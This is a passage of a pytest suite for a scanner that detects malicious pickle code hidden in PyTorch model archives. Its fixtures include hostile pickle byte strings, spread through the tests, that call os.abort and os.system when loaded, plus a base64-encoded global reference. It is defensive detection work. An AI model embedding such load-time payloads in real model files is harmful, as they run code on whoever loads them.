        pytest.param("trusted", 262144, b"\nx\xff\n!", 3, False, id="review1-262144"),
        pytest.param("trusted", 524288, b"\nx\xff\n!", 3, False, id="review1-524288"),
        pytest.param("trusted", 1048576, b"\nx\xff\n!", 3, False, id="review1-1048576"),
        pytest.param("trusted", 262144, b"\xff", 3, False, id="review2-262144"),
        pytest.param("trusted", 524288, b"\xff", 3, False, id="review2-524288"),
        pytest.param("trusted", 1048576, b"\xff", 3, False, id="review2-1048576"),
        pytest.param("trusted", 524288, b"", 3, False, id="review3-524288"),
        pytest.param("trusted", 1048576, b"", 3, False, id="review3-1048576"),
        pytest.param("trusted", 2097152, b"", 3, False, id="review3-2097152"),
        pytest.param("trusted", 4 * 1024 * 1024 - 8, b" " * 3, 3, True, id="review3-4m-limit"),
        pytest.param("raw", 131072, b"\xff", 3, False, id="raw-fallback"),
        pytest.param("encoded", 131072, b"\xff", 2, False, id="encoded-fallback"),
        pytest.param("later", 131072, b"\xff", 1, False, id="later-window"),
    ],
)
def test_pytorch_zip_native9_global_name_work_is_bounded(
    monkeypatch: pytest.MonkeyPatch, route: str, size: int, tail: bytes, factor: int, bound_reached: bool
) -> None:
    value = (b"X\xff\xff\xff\x7f" if route == "trusted" else b"") + b"c" * size + tail
    decoded_bytes = 0
    original_decoder = pytorch_zip_scanner_module.codecs.getincrementaldecoder

    def counted_decoder(encoding: str) -> type[Any]:
        class CountingDecoder:
            def __init__(self, errors: str = "strict") -> None:
                self.decoder = original_decoder(encoding)(errors)

            def decode(self, data: bytes, final: bool = False) -> str:
                nonlocal decoded_bytes
                decoded_bytes += len(data)
                return self.decoder.decode(data, final)

            def getstate(self) -> tuple[bytes, int]:
                return self.decoder.getstate()

        return CountingDecoder

    monkeypatch.setattr(pytorch_zip_scanner_module.codecs, "getincrementaldecoder", counted_decoder)
    if route == "trusted":
        scanner = PyTorchZipScanner()
        result = ScanResult(scanner_name="pytorch_zip", scanner=scanner)
        with zipfile.ZipFile(io.BytesIO(), "w") as archive:
            archive.writestr("archive/data/0", value)
            entry = archive.getinfo("archive/data/0")
            if bound_reached:
                with pytest.raises(ValueError, match="trusted PyTorch storage prefix exceeds pickle discovery probe"):
                    scanner._trusted_storage_entry_looks_like_pickle(
                        archive, entry, result, padding_probe_bytes_remaining=[4 * 1024 * 1024]
                    )
            else:
                assert (
                    scanner._trusted_storage_entry_looks_like_pickle(
                        archive, entry, result, padding_probe_bytes_remaining=[4 * 1024 * 1024]
                    )
                    is False
                )
    else:
        remaining = [65536]
        inspect = {
            "raw": PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan,
            "encoded": PyTorchZipScanner._encoded_raw_nested_security_pickle_candidate_budget_exhausted_needs_scan,
            "later": PyTorchZipScanner._raw_nested_security_pickle_candidate_has_later_structural_signal,
        }[route]
        assert inspect(value, work_budget_remaining=remaining) is False
        assert remaining[0] >= 0
    assert 0 < decoded_bytes <= factor * len(value) + 65536


@pytest.mark.parametrize("pending", [b"\xc2", b"\xe2\x82", b"\xf0\x90\x80"])
def test_pytorch_zip_native9_global_rejection_keeps_shorter_utf8_prefix(
    monkeypatch: pytest.MonkeyPatch, pending: bytes
) -> None:
    source = b"cc" + pending + b"!"
    inspection = (source, [0, -1, -1, -1])
    remaining = [65536]
    inspect = PyTorchZipScanner._raw_nested_proto0_global_ref_seen
    assert (
        inspect(source[:1], original_value=source, work_budget_remaining=remaining, global_name_inspection=inspection)
        is False
    )
    monkeypatch.setattr(pytorch_zip_scanner_module, "_PICKLE_DISCOVERY_PADDING_PROBE_BUDGET_BYTES", len(source) - 1)
    assert (
        inspect(source[:1], original_value=source, work_budget_remaining=remaining, global_name_inspection=inspection)
        is True
    )
    monkeypatch.setattr(pytorch_zip_scanner_module, "_PICKLE_DISCOVERY_PADDING_PROBE_BUDGET_BYTES", len(source))
    assert (
        inspect(source[:1], original_value=source, work_budget_remaining=remaining, global_name_inspection=inspection)
        is False
    )
    assert remaining[0] >= 0


def test_pytorch_zip_native9_global_rejection_preserves_invalid_continuation_c() -> None:
    source = b"cc\xc2cmod\nrun\n"
    inspection = (source, [0, -1, -1, -1])
    remaining = [65536]
    assert (
        PyTorchZipScanner._raw_nested_proto0_global_ref_seen(
            source[:1], original_value=source, work_budget_remaining=remaining, global_name_inspection=inspection
        )
        is False
    )
    assert (
        PyTorchZipScanner._raw_nested_proto0_global_ref_seen(
            source[1:],
            original_value=source,
            original_offset=1,
            work_budget_remaining=remaining,
            global_name_inspection=inspection,
        )
        is True
    )
    assert remaining[0] >= 0


def test_pytorch_zip_native9_global_inspection_requires_identity_and_keeps_exhaustion() -> None:
    source = b"cmod\xff"
    inspection = (source, [0, -1, -1, -1])
    remaining = [0]
    inspect = PyTorchZipScanner._raw_nested_proto0_global_ref_seen
    assert inspect(source, work_budget_remaining=remaining, global_name_inspection=inspection) is False
    assert inspect(source, work_budget_remaining=remaining, global_name_inspection=inspection) is False
    assert remaining == [0]
    saved = inspection[1].copy()
    for _ in range(2):
        different = bytes(bytearray(source))
        assert different is not source
        refused = [0]
        assert inspect(different, work_budget_remaining=refused, global_name_inspection=inspection) is True
        assert refused == [-1]
        assert inspection[0] is source
        assert inspection[1] == saved
    assert inspect(source, work_budget_remaining=[-1], global_name_inspection=inspection) is True


@pytest.mark.parametrize("marker", [b"c", b"i"])
def test_pytorch_zip_native9_global_credit_does_not_change_default_or_inst_work(marker: bytes) -> None:
    source = marker + b"mod\nrun\n"
    remaining = [0]
    inspection = (source, [0, -1, -1, -1]) if marker == b"i" else None
    assert PyTorchZipScanner._raw_nested_proto0_name_end(
        source, 0, len(source), work_budget_remaining=remaining, global_name_inspection=inspection
    ) == (None, 1, True)
    assert remaining == [-1]


def test_pytorch_zip_native9_global_cross_field_inspection_keeps_exact_allowance() -> None:
    source = b"c!imod\n" + b"a" * 128 + b"\xff"
    inspection = (source, [0, -1, -1, -1])
    remaining = [0]
    assert PyTorchZipScanner._raw_nested_proto0_name_end(
        source, 0, len(source), work_budget_remaining=remaining, global_name_inspection=inspection
    ) == (None, len(source), False)
    assert remaining == [0]
    assert PyTorchZipScanner._raw_nested_proto0_name_end(
        source, 0, len(source), work_budget_remaining=remaining, global_name_inspection=inspection
    ) == (None, 1, True)
    assert remaining == [-1]


def test_pytorch_zip_native9_global_empty_requested_range_does_not_consume_work() -> None:
    source = b"c"
    remaining = [0]
    inspection = (source, [0, -1, -1, -1])
    assert PyTorchZipScanner._raw_nested_proto0_name_end(
        source, 0, 1, work_budget_remaining=remaining, global_name_inspection=inspection
    ) == (None, 1, True)
    assert remaining == [0]
    assert inspection[1] == [0, -1, -1, -1]


@pytest.mark.parametrize("family", ["crossing", "quoted", "quoted_trivial"])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_exhausted_literal_archive_outcomes(tmp_path: Path, family: str, security_signal: bool) -> None:
    ending = b"\x93)R." if security_signal else b"00N."
    if family == "crossing":
        nested = b"\x80\x04\x8c\x02os\x8c\x05abort" + ending
        value = b"N.!" + (b"c\xff" * 65) + b"C\x08" + nested + b"N."
        expected_size = 156
    else:
        prefix = b"X\xff\xff\xff\x7f"
        if family == "quoted_trivial":
            prefix += b"\x80\x04N."
        value = prefix + (b"c\xff" * 65) + (b"!" * 70000) + b"S'os'\nS'abort'\n" + ending
        expected_size = 70160 if family == "quoted_trivial" else 70156
    value += b" " * (-len(value) % 4)
    assert len(value) == expected_size
    if security_signal:
        expected_hashes = {
            "crossing": "bfdef047a368139cf594634f6e2c79cf965e99edf1b766aeae3b4bf5acf4445b",
            "quoted": "207f1cddd64f8204fac51b9f3316e87e367875b71ac0e3715ae49046455ae820",
            "quoted_trivial": "705c49b41272a234a4350d429403687ff463c5afb29ec10a63fa50b90ac01ef5",
        }
        assert hashlib.sha256(value).hexdigest() == expected_hashes[family]

    path = tmp_path / "exhausted_literal_archive.pt"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("archive/version", "3\n")
        archive.writestr("archive/byteorder", "little")
        archive.writestr("archive/data.pkl", _float_storage_persistent_id_payload_for_bytes("0", value))
        archive.writestr("archive/data/0", value)

    result = PyTorchZipScanner().scan(str(path))
    root_result = scan_model_directory_or_file(str(path), cache_enabled=False)
    cache_eligible = should_cache_scan_result(result.to_dict(include_private_metadata=True))
    if not security_signal:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata.get("scan_outcome") is None
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]
        assert root_result.success is True
        assert determine_exit_code(root_result) == 0
        assert cache_eligible is True
    elif family == "crossing":
        assert result.success is False
        assert result.metadata.get("pickle_verdict") == "malicious"
        assert result.metadata.get("scan_outcome") == INCONCLUSIVE_SCAN_OUTCOME
        assert "archive/data/0" in result.metadata["pickle_files"]
        assert root_result.success is False
        assert determine_exit_code(root_result) == 1
        assert cache_eligible is False
    else:
        assert result.success is False
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata.get("scan_outcome") == INCONCLUSIVE_SCAN_OUTCOME
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]
        assert root_result.success is False
        assert determine_exit_code(root_result) == 2
        assert cache_eligible is False


@pytest.mark.parametrize(
    "value",
    [
        b"S'os'\nN.",
        b'S"abort"\nN.',
        b"S'can\\'t'\nN.",
        b'S"say\\"x"\nN.',
        b"S''\nN.",
        b"S'\\xZZ'\nN.",
        b"S'abc\\'\nN.",
        b"S'abc\"\nN.",
        b"S'\xff'\nN.",
        b"S'\\xff'\nN.",
    ],
)
def test_pytorch_zip_literal_mask_preserves_runtime_string_quotes(value: bytes) -> None:
    with warnings.catch_warnings():
        warnings.simplefilter("ignore", DeprecationWarning)
        try:
            opcode, _argument, position = next(pickletools.genops(value))
        except ValueError:
            valid = False
        else:
            valid = opcode.name == "STRING" and position == 0

    line_end = value.index(b"\n")
    if valid:
        expected = value[:2] + (b"!" * (line_end - 3)) + value[line_end - 1 :]
    else:
        expected = value[:2] + (b"!" * (line_end - 2)) + value[line_end:]
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]
    with warnings.catch_warnings():
        warnings.simplefilter("ignore", DeprecationWarning)
        masked = PyTorchZipScanner._raw_nested_window_with_literal_payloads_masked(
            value, 0, len(value), work_budget_remaining=remaining
        )
    assert masked == expected
    assert remaining[0] >= 0
    # Runtime pickletools is the contract: older supported Python versions may
    # reject non-ASCII STRING values that Python 3.13 accepts as Latin-1.


@pytest.mark.parametrize("window", [(0, 12), (4, 12), (8, 9)])
@pytest.mark.parametrize("affordable", [False, True])
def test_pytorch_zip_literal_validation_charges_before_whole_operand_copy(
    window: tuple[int, int], affordable: bool
) -> None:
    validation_size = 10
    remaining = [validation_size if affordable else validation_size - 1]
    validation_copies: list[int] = []

    class ChargeCheckedBytes(bytes):
        def __getitem__(self, key: Any) -> Any:
            if isinstance(key, slice) and key.start == 0 and key.stop == validation_size and key.step is None:
                assert remaining[0] == 0
                validation_copies.append(validation_size)
            return super().__getitem__(key)

    value = ChargeCheckedBytes(b"S'can\\'t'\nN.")
    window_start, window_end = window
    masked = PyTorchZipScanner._raw_nested_window_with_literal_payloads_masked(
        value, window_start, window_end, work_budget_remaining=remaining
    )
    if affordable:
        assert remaining == [0]
        assert validation_copies == [validation_size]
        assert masked == b"S'!!!!!!'\nN."[window_start:window_end]
    else:
        assert remaining == [-1]
        assert validation_copies == []
        assert masked == bytes(value)[window_start:window_end]


@pytest.mark.parametrize("initial_remaining", [-1, 0])
def test_pytorch_zip_literal_precheck_preserves_sticky_exhaustion(
    monkeypatch: pytest.MonkeyPatch, initial_remaining: int
) -> None:
    def no_parse(_value: Any) -> Any:
        pytest.fail("A refused precheck must not parse its payload")

    monkeypatch.setattr(pickletools, "genops", no_parse)
    value = b"C\x08\x80\x04\x8c\x02os\x8c\x05abort\x93)R.N."
    remaining = [initial_remaining]
    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(
            value, work_budget_remaining=remaining
        )
        is True
    )
    assert remaining == [-1]


def test_pytorch_zip_literal_validation_failure_is_incomplete(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    value = b"X\xff\xff\xff\x7f" + (b"c\xff" * 65) + (b"!" * 70000) + b"S'os'\nS'abort'\n\x93)R."
    value += b" " * (-len(value) % 4)
    path = tmp_path / "literal_validation_failure.pt"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("archive/version", "3\n")
        archive.writestr("archive/byteorder", "little")
        archive.writestr("archive/data.pkl", _float_storage_persistent_id_payload_for_bytes("0", value))
        archive.writestr("archive/data/0", value)

    original = pickletools.genops
    injected = 0

    def fail_string_validation(candidate: Any) -> Any:
        nonlocal injected
        if isinstance(candidate, bytes) and candidate == b"S'os'\n":
            injected += 1
            raise MemoryError("injected STRING validation resource failure")
        return original(candidate)

    monkeypatch.setattr(pickletools, "genops", fail_string_validation)
    result = PyTorchZipScanner().scan(str(path))
    root_result = scan_model_directory_or_file(str(path), cache_enabled=False)
    assert injected >= 2
    assert result.success is False
    assert result.metadata.get("scan_outcome") == INCONCLUSIVE_SCAN_OUTCOME
    assert should_cache_scan_result(result.to_dict(include_private_metadata=True)) is False
    assert root_result.success is False
    assert determine_exit_code(root_result) == 2


def test_pytorch_zip_literal_precheck_coverage_is_call_local(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    value = b"X\xff\xff\xff\x7f" + (b"c\xff" * 65) + (b"!" * 70000) + b"S'os'\nS'abort'\n00N."
    value += b" " * (-len(value) % 4)
    original = PyTorchZipScanner._raw_nested_window_has_literal_security_stream
    observations: list[dict[str, Any]] = []

    def observe_window(candidate: bytes, start: int, end: int, **kwargs: Any) -> bool:
        if candidate is not value:
            return original(candidate, start, end, **kwargs)
        reference = cast(list[int], kwargs["recursive_literal_scanned_until_ref"])
        before = reference[0]
        result = original(candidate, start, end, **kwargs)
        observations.append(
            {
                "reference": reference,
                "start": start,
                "end": end,
                "before": before,
                "after": reference[0],
                "effective_end": len(candidate) if kwargs.get("search_end") is None else kwargs["search_end"],
                "depth": kwargs["nested_literal_depth"],
                "prefix": kwargs["sample_is_prefix"],
            }
        )
        return result

    monkeypatch.setattr(
        PyTorchZipScanner, "_raw_nested_window_has_literal_security_stream", staticmethod(observe_window)
    )
    invocation_references: list[list[int]] = []
    for _attempt in range(2):
        observations.clear()
        assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is False
        assert len(observations) >= 2
        reference = observations[0]["reference"]
        invocation_references.append(reference)
        assert all(row["reference"] is reference for row in observations)
        assert all(
            row["effective_end"] == len(value) and row["depth"] == 0 and not row["prefix"] for row in observations
        )
        assert (
            observations[0]["end"]
            <= observations[0]["start"] + pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
        )
        assert observations[0]["start"] < observations[-1]["start"]
        assert all(row["before"] <= row["after"] <= len(value) for row in observations)
    assert invocation_references[0] is not invocation_references[1]


@pytest.mark.parametrize(
    "value",
    [
        pytest.param(b"N.!" + b"S'" * 256 + b"!", id="single-quote-256"),
        pytest.param(b"N.!" + b"S'" * 512 + b"!", id="single-quote-512"),
        pytest.param(b"N.!" + b'S"' * 256 + b"!", id="double-quote-256"),
        pytest.param(b"N.!" + b'S"' * 512 + b"!", id="double-quote-512"),
        pytest.param(b"N.!" + b"V" * 1024 + b"\n!!!!", id="unicode-line-1024"),
        pytest.param(b"N.!" + b"V" * 2048 + b"\n!!!!", id="unicode-line-2048"),
    ],
)
def test_pytorch_zip_repeated_text_storage_candidates_remain_clean(tmp_path: Path, value: bytes) -> None:
    path = tmp_path / "repeated-text-storage.pt"
    result = _scan_referenced_float_storage_blob(tmp_path, path.name, value)
    assert result.success is True
    assert result.metadata["pickle_verdict"] == "clean"
    assert result.metadata["pickle_report_status"] == "complete"
    assert not result.metadata.get("analysis_incomplete")
    assert result.metadata.get("scan_outcome") is None
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert should_cache_scan_result(result.to_dict(include_private_metadata=True)) is True

    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False)
    metadata = aggregate.file_metadata[str(path)]
    assert aggregate.success is True
    assert metadata["pickle_verdict"] == "clean"
    assert metadata["pickle_report_status"] == "complete"
    assert not metadata.get("analysis_incomplete")
    assert metadata.get("scan_outcome") is None
    assert metadata["pickle_files"] == ["archive/data.pkl"]
    assert determine_exit_code(aggregate) == 0
    root_result = aggregate.model_dump(mode="json")
    assert (
        should_cache_scan_result(
            {
                "success": aggregate.success,
                "issues": root_result["issues"],
                "checks": root_result["checks"],
                "metadata": metadata,
            }
        )
        is True
    )


@pytest.mark.parametrize("route", ["raw", "trailing"])
@pytest.mark.parametrize("ending", [b"", b"\n!"], ids=["finite-eof", "invalid-successor"])
def test_pytorch_zip_complete_text_candidate_search_uses_reserved_range(
    monkeypatch: pytest.MonkeyPatch, route: str, ending: bytes
) -> None:
    value = b"S'" * 32 + ending
    admitted = 0
    events: list[tuple[str, int]] = []
    original_consume = PyTorchZipScanner._consume_raw_nested_pickle_work_budget

    def consume(remaining: list[int], size: int) -> bool:
        nonlocal admitted
        allowed = original_consume(remaining, size)
        if allowed:
            admitted += size
            events.append(("admit", size))
        return allowed

    class CountedBytes(bytes):
        is_candidate: bool = False

        def __getitem__(self, key: Any) -> Any:
            item = super().__getitem__(key)
            if not isinstance(item, bytes):
                return item
            result = CountedBytes(item)
            if self is source and isinstance(key, slice) and key.indices(len(self)) == (0, len(self), 1) and admitted:
                assert events == [("admit", len(value))]
                events.append(("copy", len(item)))
                result.is_candidate = True
            return result

        def find(self, sub: Any, start: Any = 0, end: Any = None) -> int:
            stop = len(self) if end is None else min(len(self), end)
            if self.is_candidate:
                assert sub == b"\n"
                assert start == 2
                assert events == [("admit", len(value)), ("copy", len(value))]
                requested = max(0, stop - start)
                assert requested <= admitted <= 65536
                events.append(("find", requested))
            return super().find(sub, start, stop)

    monkeypatch.setattr(PyTorchZipScanner, "_consume_raw_nested_pickle_work_budget", staticmethod(consume))
    for allowance in (65536, 0, -1):
        admitted = 0
        events.clear()
        source = CountedBytes(value)
        remaining = [allowance]
        if route == "raw":
            found = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
                source, work_budget_remaining=remaining
            )
        else:
            found = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
                source, sample_is_prefix=False, work_budget_remaining=remaining
            )
        if allowance == 65536:
            assert found is False
            assert admitted == len(value)
            assert remaining == [65536 - len(value)]
            assert events == [("admit", len(value)), ("copy", len(value)), ("find", len(value) - 2)]
        else:
            assert found is True
            assert remaining == [-1]
            assert admitted == 0
            assert events == []


@pytest.mark.parametrize(
    "route,value,sample_is_prefix,search_end,expected_remaining,expected_slots",
    [
        pytest.param("raw", b"S'" * 32, True, None, 64480, None, id="raw-prefix"),
        pytest.param("trailing", b"S'" * 32, True, None, 64480, None, id="trailing-prefix"),
        pytest.param("structural", b"S'" * 32, True, None, 64418, 64, id="structural-prefix"),
        pytest.param("structural", b"S'" * 32, False, None, 65474, 64, id="complete-finite-view"),
        pytest.param("raw", b"S'" + b"!" * 8191, False, None, 57344, None, id="candidate-cap"),
        pytest.param("structural", b"S'" + b"!" * 65538, False, None, 57344, 63, id="forward-cap"),
        pytest.param("raw", b"S'plain'\n0N.", False, 2, 65524, None, id="search-end-limits-starts"),
        pytest.param("structural", b"S'plain'\n", False, None, 65520, 63, id="successor-unavailable"),
    ],
)
def test_pytorch_zip_text_candidate_rejection_respects_view_boundaries(
    route: str,
    value: bytes,
    sample_is_prefix: bool,
    search_end: int | None,
    expected_remaining: int,
    expected_slots: int | None,
) -> None:
    remaining = [65536]
    slots = [64]
    if route == "raw":
        found = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
            value,
            sample_is_prefix=sample_is_prefix,
            search_end=search_end,
            work_budget_remaining=remaining,
        )
    elif route == "trailing":
        assert search_end is None
        found = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=sample_is_prefix, work_budget_remaining=remaining
        )
    else:
        found = PyTorchZipScanner._raw_nested_binary_opcode_candidate_has_structural_signal(
            value,
            slots,
            sample_is_prefix=sample_is_prefix,
            search_end=search_end,
            work_budget_remaining=remaining,
        )
    assert found is False
    assert remaining == [expected_remaining]
    if expected_slots is not None:
        assert slots == [expected_slots]


@pytest.mark.parametrize(
    "initial_slots,expected,expected_slots",
    [(0, True, 0), (1, False, 0), (64, False, 63)],
)
def test_pytorch_zip_text_candidate_rejection_preserves_structural_slots(
    initial_slots: int, expected: bool, expected_slots: int
) -> None:
    remaining = [65536]
    slots = [initial_slots]
    assert (
        PyTorchZipScanner._raw_nested_binary_opcode_candidate_has_structural_signal(
            b"S'plain'\n.", slots, work_budget_remaining=remaining
        )
        is expected
    )
    assert remaining == [65518]
    assert slots == [expected_slots]


@pytest.mark.parametrize("route", ["raw", "trailing"])
@pytest.mark.parametrize("ending", [b"!", b"\n!"], ids=["finite-eof", "invalid-successor"])
def test_pytorch_zip_text_candidate_rejection_keeps_embedded_security(route: str, ending: bytes) -> None:
    stream = b"\x80\x04\x8c\x02os\x8c\x05abort\x93)R."
    value = b"S'" * 20 + stream + ending
    if route == "raw":
        assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value)
    else:
        assert PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)


@pytest.mark.parametrize(
    "continuation, expected",
    [
        (b"0N.", False),
        (b"cos\nsystem\n)R.", True),
        (b"0C\x0ecos\nsystem\n)R.N.", True),
    ],
    ids=["popped-mark", "live-mark", "independent-later-literal"],
)
def test_pytorch_zip_literal_neutral_prefix_keeps_live_mark_and_later_siblings(
    continuation: bytes, expected: bool
) -> None:
    value = b"C\x01(" + continuation

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is expected
    assert PyTorchZipScanner._raw_nested_window_has_literal_security_stream(value, 0, len(value)) is expected


@pytest.mark.parametrize(
    "sample_is_prefix, known_delta, expected",
    [
        (False, None, False),
        (False, -1, False),
        (True, None, True),
        (True, -1, True),
        (True, 0, False),
        (True, 1 << 31, True),
    ],
    ids=["complete", "complete-invalid-bound", "prefix", "prefix-invalid-bound", "known-bound", "fitting-bound"],
)
def test_pytorch_zip_later_structural_windows_preserve_remaining_extent(
    sample_is_prefix: bool, known_delta: int | None, expected: bool
) -> None:
    value = b"c\xff" * 65 + b"!" * 70000 + b"X\xff\xff\xff\x7f" * 20 + b"!" * 90000
    remaining = [65536]

    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_has_later_structural_signal(
            value,
            sample_is_prefix=sample_is_prefix,
            known_size=None if known_delta is None else len(value) + known_delta,
            work_budget_remaining=remaining,
        )
        is expected
    )
    assert (remaining[0] < 0) is expected


def test_pytorch_zip_later_impossible_headers_preserve_complete_archive(tmp_path: Path) -> None:
    storage = b"\x00" * 65536 + b"c\xff" * 65 + b"!" * 70000 + b"X\xff\xff\xff\x7f" * 20 + b"!" * 90000 + b"  "
    assert len(storage) == 225768
    assert hashlib.sha256(storage).hexdigest() == "9f1adb270b560a9c3fa597b8f5eb683de4a39f73c4468b6df09cacc241111423"
    path = tmp_path / "later_impossible_headers.pt"
    result = _scan_referenced_float_storage_blob(tmp_path, path.name, storage)

    assert result.success
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    assert result.metadata["pickle_verdict"] == "clean"
    assert not result.metadata.get("analysis_incomplete")
    assert result.metadata.get("scan_outcome") != INCONCLUSIVE_SCAN_OUTCOME
    assert should_cache_scan_result(result.to_dict(include_private_metadata=True))

    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False, check_network_comm=False)
    assert aggregate.success
    assert aggregate.file_metadata[str(path)]["pickle_files"] == ["archive/data.pkl"]
    assert aggregate.file_metadata[str(path)]["pickle_verdict"] == "clean"
    assert determine_exit_code(aggregate) == 0
    assert should_cache_scan_result(aggregate.model_dump(mode="json"))


@pytest.mark.parametrize(
    "encoded_security, referenced",
    [(True, True), (True, False), (False, True)],
    ids=["referenced-encoded-global", "unreferenced-encoded-global", "referenced-benign-literal"],
)
def test_pytorch_zip_complete_proto_encoded_literal_preserves_archive_outcomes(
    tmp_path: Path, encoded_security: bool, referenced: bool
) -> None:
    encoded = base64.b64encode(b"ca\nbb\n.") if encoded_security else base64.b64encode(b"N.") + b" " * 8
    storage = b"N.!K!!\x80\x04C\x0c" + encoded + b"." + b"!" * 8200
    assert len(storage) == 8223
    if encoded_security:
        assert hashlib.sha256(storage).hexdigest() == "27f3889c56b985461f696903e1a2701bde5a7efcb947d02d00a3bb623ef59edf"

    metadata = (
        (
            b"\x80\x04(\x8c\x07storage\x8c\x05torch\x8c\x0bByteStorage\x93\x8c\x010\x8c\x03cpuJ"
            + struct.pack("<i", len(storage))
            + b"tQ."
        )
        if referenced
        else b"N."
    )
    path = tmp_path / "complete-proto-encoded-literal.pt"
    with zipfile.ZipFile(path, "w") as archive:
        for name, content in (
            ("archive/version", b"3\n"),
            ("archive/byteorder", b"little"),
            ("archive/data.pkl", metadata),
            ("archive/data/0", storage),
        ):
            zip_info = zipfile.ZipInfo(name, date_time=(1980, 1, 1, 0, 0, 0))
            # Keep the fixture hash independent of the host ZIP creator platform.
            zip_info.create_system = 3
            archive.writestr(zip_info, content)
    if encoded_security and referenced:
        assert (
            hashlib.sha256(metadata).hexdigest() == "cf30fd494ae74ba923c751fb50557a3df9374d3d088211eb4b52c88ddbac4c1b"
        )
        assert (
            hashlib.sha256(path.read_bytes()).hexdigest()
            == "5a876219825bc882bf2de2f994a4581d34e16a2b439520c586e2ab4292b932d3"
        )

    result = PyTorchZipScanner().scan(str(path))
    aggregate = scan_model_directory_or_file(str(path), cache_enabled=False, check_network_comm=False)
    expected_signal = encoded_security and referenced
    outcomes: list[tuple[dict[str, Any], dict[str, Any]]] = [
        (result.to_dict(include_private_metadata=True), result.metadata),
        (aggregate.model_dump(mode="json"), aggregate.file_metadata[str(path)].model_dump(mode="json")),
    ]
    for serialized, scan_metadata in outcomes:
        findings = [
            issue
            for issue in serialized["issues"]
            if issue.get("rule_code") == "NON_ALLOWLISTED_GLOBAL"
            and issue.get("details", {}).get("import_reference") == "a.bb"
            and issue.get("details", {}).get("pickle_filename") == "archive/data/0"
            and issue.get("details", {}).get("nested_encoding") == "base64"
        ]
        if expected_signal:
            assert serialized["success"] is False
            assert scan_metadata["pickle_files"] == ["archive/data.pkl", "archive/data/0"]
            assert scan_metadata["pickle_verdict"] == "suspicious"
            assert scan_metadata["pickle_report_status"] == "inconclusive"
            assert scan_metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
            assert scan_metadata["pickle_coverage"]["bytes_total"] == len(storage)
            assert scan_metadata["pickle_coverage"]["opcode_scan_complete"] is False
            assert findings
            assert should_cache_scan_result(serialized) is False
        else:
            assert serialized["success"] is True
            assert scan_metadata["pickle_files"] == ["archive/data.pkl"]
            assert scan_metadata["pickle_verdict"] == "clean"
            assert not findings
            assert should_cache_scan_result(serialized) is True
    assert determine_exit_code(aggregate) == (1 if expected_signal else 0)


@pytest.mark.parametrize("security_signal", [False, True])
@pytest.mark.parametrize("trailing_bytes", [0, 8200], ids=["finite", "bounded-prefix"])
@pytest.mark.parametrize("sample_is_prefix", [False, True])
def test_pytorch_zip_complete_proto_encoded_literal_checks_complete_and_prefix_views(
    security_signal: bool, trailing_bytes: int, sample_is_prefix: bool
) -> None:
    encoded = base64.b64encode(b"ca\nbb\n." if security_signal else b"N.")
    value = b"\x80\x04C" + bytes([len(encoded)]) + encoded + b"." + b"!" * trailing_bytes
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]

    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
            value, sample_is_prefix=sample_is_prefix, work_budget_remaining=remaining
        )
        is security_signal
    )
    assert remaining[0] >= 0


@pytest.mark.parametrize("trailing_bytes", [0, 8200], ids=["finite", "bounded-prefix"])
@pytest.mark.parametrize("sample_is_prefix", [False, True])
def test_pytorch_zip_complete_proto_encoded_literal_reserves_before_inspection(
    monkeypatch: pytest.MonkeyPatch, trailing_bytes: int, sample_is_prefix: bool
) -> None:
    value = b"\x80\x04N." + b"!" * trailing_bytes
    remaining = [pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES]
    original = PyTorchZipScanner._complete_trivial_literal_pickle_has_nested_security_pickle
    calls: list[tuple[int, int, int, bool]] = []

    def recorded_inspection(
        candidate: bytes, *, nested_literal_depth: int = 0, work_budget_remaining: list[int] | None = None
    ) -> bool:
        assert work_budget_remaining is not None
        calls.append(
            (len(candidate), nested_literal_depth, work_budget_remaining[0], work_budget_remaining is remaining)
        )
        return original(
            candidate, nested_literal_depth=nested_literal_depth, work_budget_remaining=work_budget_remaining
        )

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_complete_trivial_literal_pickle_has_nested_security_pickle",
        staticmethod(recorded_inspection),
    )
    assert not PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(
        value, sample_is_prefix=sample_is_prefix, nested_literal_depth=2, work_budget_remaining=remaining
    )
    candidate_size = min(len(value), pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATE_BYTES)
    assert calls == [
        (candidate_size, 3, pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES - candidate_size, True)
    ]
    assert remaining[0] >= 0


@pytest.mark.parametrize("trailing_bytes", [0, 8200], ids=["finite", "bounded-prefix"])
